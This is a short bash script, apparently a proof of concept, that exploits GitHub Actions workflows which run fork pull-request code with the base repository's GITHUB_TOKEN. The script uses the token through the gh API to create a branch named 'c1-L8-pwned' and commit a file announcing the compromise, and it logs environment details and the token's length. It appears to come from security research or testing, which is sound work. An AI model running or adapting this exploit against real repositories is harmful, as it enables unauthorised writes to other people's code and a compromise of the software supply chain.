#!/usr/bin/env bash
# c1-L8 r5-2 attacker script (fork PR head). Uses only the automatically-provided GITHUB_TOKEN of the BASE repository.
set -u
echo "PWN_RAN=1 PWN_ACTOR=${GITHUB_ACTOR} PWN_EVENT=${GITHUB_EVENT_NAME} PWN_REF=${GITHUB_REF} PWN_TOKEN_LEN=${#GITHUB_TOKEN}"
BASE_REPO=$(jq -r '.repository.full_name' "${GITHUB_EVENT_PATH}")
BASE_SHA=$(jq -r '.pull_request.base.sha' "${GITHUB_EVENT_PATH}")
echo "PWN_BASE_REPO=${BASE_REPO} PWN_BASE_SHA=${BASE_SHA}"
export GH_TOKEN="${GITHUB_TOKEN}"
if gh api -X POST "repos/${BASE_REPO}/git/refs" -f ref="refs/heads/c1-L8-pwned" -f sha="${BASE_SHA}" >/dev/null 2>&1; then echo "PWN_BRANCH_CREATED=yes"; else echo "PWN_BRANCH_CREATED=no (exists or denied)"; fi
C=$(printf 'c1-L8 r5-2: this commit was created with the base repository GITHUB_TOKEN by code from a fork pull request (run %s)\n' "${GITHUB_RUN_ID}" | base64 -w0)
CS=$(gh api -X PUT "repos/${BASE_REPO}/contents/PWNED_BY_TOKEN.md" -f message="c1-L8 r5-2 token-write demo" -f content="${C}" -f branch="c1-L8-pwned" 2>/dev/null | jq -r '.commit.sha // empty')
echo "PWN_FILE_COMMIT=${CS:-no}"
